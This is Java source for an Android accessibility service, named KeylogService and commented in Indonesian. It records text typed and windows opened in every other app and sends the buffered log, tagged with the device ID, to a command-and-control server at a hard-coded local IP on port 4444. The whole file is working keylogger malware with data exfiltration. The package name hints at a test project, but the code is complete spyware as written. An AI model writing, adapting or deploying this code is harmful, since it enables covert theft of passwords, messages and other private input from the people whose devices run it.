package com.ujicoba;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.provider.Settings;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

/**
 * Menangkap teks yang diketik user di aplikasi mana pun.
 * WAJIB di-enable manual oleh user:
 *   Settings -> Accessibility -> System Accessibility -> ON
 */
public class KeylogService extends AccessibilityService {

    private static final String TAG = "KeylogService";
    private static final String C2_BASE = "http://192.168.1.3:4444";

    private String deviceId;
    private String lastPkg = "";
    private final StringBuilder buffer = new StringBuilder();
    private long lastFlush = 0;
    private static final long FLUSH_INTERVAL_MS = 3000;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        deviceId = Settings.Secure.getString(
            getContentResolver(), Settings.Secure.ANDROID_ID);
        if (deviceId == null) deviceId = "unknown";

        AccessibilityServiceInfo info = getServiceInfo();
        if (info != null) {
            info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
            info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
            info.flags |= AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS
                       |  AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS;
            info.notificationTimeout = 100;
            setServiceInfo(info);
        }
        Log.i(TAG, "KeylogService connected");
        sendLog("KEYLOG_SERVICE_STARTED");
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;

        try {
            CharSequence pkgName = event.getPackageName();
            String pkg = pkgName != null ? pkgName.toString() : "";

            if (pkg.equals(getPackageName())) return;

            int type = event.getEventType();
            StringBuilder entry = new StringBuilder();

            if (type == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
                CharSequence text = getFullText(event);
                if (text != null && text.length() > 0) {
                    entry.append(pkg).append(" | TEXT: ").append(text);
                }
            } else if (type == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
                CharSequence text = event.getText() != null && !event.getText().isEmpty()
                    ? event.getText().get(0) : "";
                entry.append(pkg).append(" | FOCUS: ").append(text);
            } else if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                CharSequence cls = event.getClassName();
                if (!pkg.equals(lastPkg)) {
                    lastPkg = pkg;
                    entry.append(pkg).append(" | WINDOW: ")
                         .append(cls != null ? cls : "");
                }
            }

            if (entry.length() > 0) {
                buffer.append(entry).append("\n");
            }

            long now = System.currentTimeMillis();
            if (now - lastFlush > FLUSH_INTERVAL_MS && buffer.length() > 0) {
                flushBuffer();
            }
        } catch (Exception e) {
            Log.e(TAG, "onAccessibilityEvent error", e);
        }
    }

    private CharSequence getFullText(AccessibilityEvent event) {
        AccessibilityNodeInfo source = event.getSource();
        if (source != null && source.getText() != null) {
            return source.getText();
        }
        if (event.getText() != null) {
            StringBuilder sb = new StringBuilder();
            for (CharSequence cs : event.getText()) {
                if (sb.length() > 0) sb.append(" ");
                sb.append(cs);
            }
            return sb;
        }
        return null;
    }

    private void flushBuffer() {
        if (buffer.length() == 0) return;
        final String payload = buffer.toString();
        buffer.setLength(0);
        lastFlush = System.currentTimeMillis();
        sendLog(payload);
    }

    private void sendLog(String text) {
        if (text == null || text.isEmpty()) return;
        new Thread(() -> {
            HttpURLConnection c = null;
            try {
                URL url = new URL(C2_BASE + "/keylog");
                c = (HttpURLConnection) url.openConnection();
                c.setRequestMethod("POST");
                c.setDoOutput(true);
                c.setConnectTimeout(5000);
                c.setReadTimeout(5000);
                c.setRequestProperty("X-Device-ID", deviceId);
                c.setRequestProperty("User-Agent", "Android-C2-Agent/1.0");
                c.setRequestProperty("Content-Type", "text/plain; charset=utf-8");
                byte[] data = text.getBytes(StandardCharsets.UTF_8);
                try (OutputStream os = c.getOutputStream()) {
                    os.write(data);
                    os.flush();
                }
                int code = c.getResponseCode();
                Log.d(TAG, "keylog -> " + code + " (" + data.length + " bytes)");
            } catch (Exception e) {
                Log.e(TAG, "sendLog error", e);
            } finally {
                if (c != null) c.disconnect();
            }
        }, "KeylogSender").start();
    }

    @Override
    public void onInterrupt() {
        Log.w(TAG, "KeylogService interrupted");
    }
}
